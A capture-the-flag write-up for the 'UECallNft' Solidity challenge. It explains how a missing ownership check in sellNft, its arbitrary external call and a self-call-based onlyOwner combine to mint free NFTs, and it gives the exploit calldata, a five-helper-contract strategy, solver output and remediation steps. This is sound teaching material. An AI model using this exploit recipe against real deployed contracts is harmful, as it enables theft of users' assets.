# UECallNft Write-Up

## Challenge

The goal is to solve the challenge in [`src/Challenge.sol`](/home/ryan/Downloads/ctf/uecallnft-99e2ebec-b000-47df-8234-c3ede936ba97/src/Challenge.sol) by making:

```solidity
nftContract.balanceOf(PLAYER) >= 5
```

The prompt says:

> An exclusive NFT collection. 5 have already been minted. Can you get 5 of your own without paying?

## Contracts

The relevant logic is in [`src/UECallNft.sol`](/home/ryan/Downloads/ctf/uecallnft-99e2ebec-b000-47df-8234-c3ede936ba97/src/UECallNft.sol).

Important functions:

- `mintUEC()`: public paid mint for `0.01 ether`
- `mintOwner(address)`: privileged mint
- `sellNft(uint256,address,bytes)`: refund path that performs an external call

The deployment script in [`script/Deploy.s.sol`](/home/ryan/Downloads/ctf/uecallnft-99e2ebec-b000-47df-8234-c3ede936ba97/script/Deploy.s.sol) creates the exploitable starting state:

1. Mint 5 NFTs by paying the normal price.
2. Transfer token IDs `1..5` to fixed addresses.
3. Deploy the `Challenge` contract.

That means the NFT contract starts with funds and there are already 5 live token IDs available to target.

## Vulnerability

The exploit is built from three bugs that compose cleanly.

### 1. `sellNft` can burn arbitrary token IDs

[`src/UECallNft.sol:26`](/home/ryan/Downloads/ctf/uecallnft-99e2ebec-b000-47df-8234-c3ede936ba97/src/UECallNft.sol#L26)

```solidity
function sellNft(uint256 _id, address _recipient, bytes calldata _data) external hasSoldCheck {
    if (address(this).balance < PRICE >> 2) revert ContractOutOfFunds();
    (bool _success,) = _recipient.call{value: PRICE >> 2}(_data);
    --uecsInCirculation;
    _burn(_id);
    if (!_success) revert CallFailure();
}
```

There is no ownership or approval check on `_id` before `_burn(_id)` is reached. In this contract, that means any caller can choose any existing token ID and have it burned.

### 2. `sellNft` gives the caller an arbitrary external call

The function accepts both `_recipient` and `_data`, then executes:

```solidity
_recipient.call{value: PRICE >> 2}(_data);
```

So `sellNft` is not just a refund function. It is a user-controlled call primitive.

### 3. `mintOwner` is reachable through a self-call

[`src/UECallNft.sol:47`](/home/ryan/Downloads/ctf/uecallnft-99e2ebec-b000-47df-8234-c3ede936ba97/src/UECallNft.sol#L47) and [`src/UECallNft.sol:66`](/home/ryan/Downloads/ctf/uecallnft-99e2ebec-b000-47df-8234-c3ede936ba97/src/UECallNft.sol#L66)

```solidity
function mintOwner(address _recipient) external payable onlyOwner {
    if (++uecsInCirculation > 10) revert TooManyInCirculation();
    _safeMint(_recipient, ++id);
}

modifier onlyOwner() {
    if (msg.sender != address(this)) revert OnlyOwner();
    _;
}
```

`onlyOwner` does not check for an admin EOA. It checks whether `msg.sender == address(this)`.

That means if the NFT contract can be induced to call itself, `mintOwner` succeeds.

## Exploit Idea

Call `sellNft` like this:

- `_id = one of the existing token IDs`
- `_recipient = address(nft)`
- `_data = abi.encodeCall(UECallNft.mintOwner, (PLAYER))`

Execution flow:

1. `sellNft` is entered.
2. The contract performs a self-call with `0.0025 ether` and the encoded `mintOwner(PLAYER)` calldata.
3. During that self-call, `msg.sender == address(this)`, so `onlyOwner` passes.
4. A fresh NFT is minted to `PLAYER`.
5. Control returns to `sellNft`, which decrements circulation and burns the chosen token ID.

Net result:

- one old NFT is destroyed
- one new NFT is minted to the player
- the attacker never pays the mint price

## Why Five Helper Contracts Are Needed

The only guard on `sellNft` is:

[`src/UECallNft.sol:71`](/home/ryan/Downloads/ctf/uecallnft-99e2ebec-b000-47df-8234-c3ede936ba97/src/UECallNft.sol#L71)

```solidity
modifier hasSoldCheck() {
    if (hasSold[msg.sender]) revert AlreadySoldOnce();
    _;
    hasSold[msg.sender] = true;
}
```

Each caller can only use `sellNft` once. The solution is to make five different callers.

The solver does that by deploying five tiny helper contracts. Each helper uses its constructor to call `sellNft` once, so each deployment has a unique contract address and therefore a fresh `msg.sender`.

## Solver Strategy

[`solve.py`](/home/ryan/Downloads/ctf/uecallnft-99e2ebec-b000-47df-8234-c3ede936ba97/solve.py) performs these steps:

1. Connect to the RPC and load the challenge contract.
2. Read `nftContract()` from the challenge.
3. For token IDs `1` through `5`, deploy a one-shot helper contract whose constructor:
   - calls `sellNft(tokenId, nft, abi.encodeCall(mintOwner, (PLAYER)))`
4. After five deployments, query `balanceOf(PLAYER)` and `isSolved()`.

The helper is constructed as raw initcode in Python rather than compiled from Solidity. That keeps the solve self-contained and avoids a compiler dependency.

## Successful Run

Command used:

```bash
python3 solve.py \
    "<rpc_url>" \
    "0x076a5a4da008fa7876e4f833806ff72ce10fad9280943e28c1342253e6a3b405" \
    "0x1268dB8c602C0b27cb34d0B7625855F99fD22ff4"
```

Observed output:

```text
/usr/lib/python3/dist-packages/requests/__init__.py:87: RequestsDependencyWarning: urllib3 (2.6.3) or chardet (4.0.0) doesn't match a supported version!
  warnings.warn("urllib3 ({}) or chardet ({}) doesn't match a supported "
[*] Connected  | chain 1
[*] Player     | 0x41cdf95277B82878383aD17c23fA1be1112166Ff
[*] Balance    | 1000.0000 ETH
[*] Challenge  | 0x1268dB8c602C0b27cb34d0B7625855F99fD22ff4
[*] NFT        | 0x56d1a52d9fE6B6d74C71B61c679AE016E471179e
[*] Solved     | False
[*] NFT bal    | 0
[*] Burning token 1 and minting replacement to player
    tx 7f85ebc6093375d2b8… ✓
[*] Burning token 2 and minting replacement to player
    tx 238e0b431e016b21a0… ✓
[*] Burning token 3 and minting replacement to player
    tx f35af74d5484ce3b91… ✓
[*] Burning token 4 and minting replacement to player
    tx 0816b0241fdac8b43e… ✓
[*] Burning token 5 and minting replacement to player
    tx 07b818f22d0cbfc168… ✓
[*] Final NFT balance | 5
[*] Solved            | True
```

## Root Cause

This challenge is effectively solved by the combination of:

- missing authorization in `sellNft`
- arbitrary external call inside `sellNft`
- privileged self-call design in `onlyOwner`

Any one of these issues would be concerning. Combined, they allow arbitrary destruction of existing NFTs and free minting of new NFTs to the attacker.

## Remediation

To fix the contract:

1. Require the seller to own the NFT or be approved for it.
2. Remove arbitrary target-plus-calldata execution from `sellNft`.
3. Follow checks-effects-interactions and avoid external calls before state updates.
4. Replace `onlyOwner` with real ownership semantics if privileged minting is intended.

## Final Result

The player starts with zero NFTs and ends with five NFTs without paying mint price. The challenge is solved.
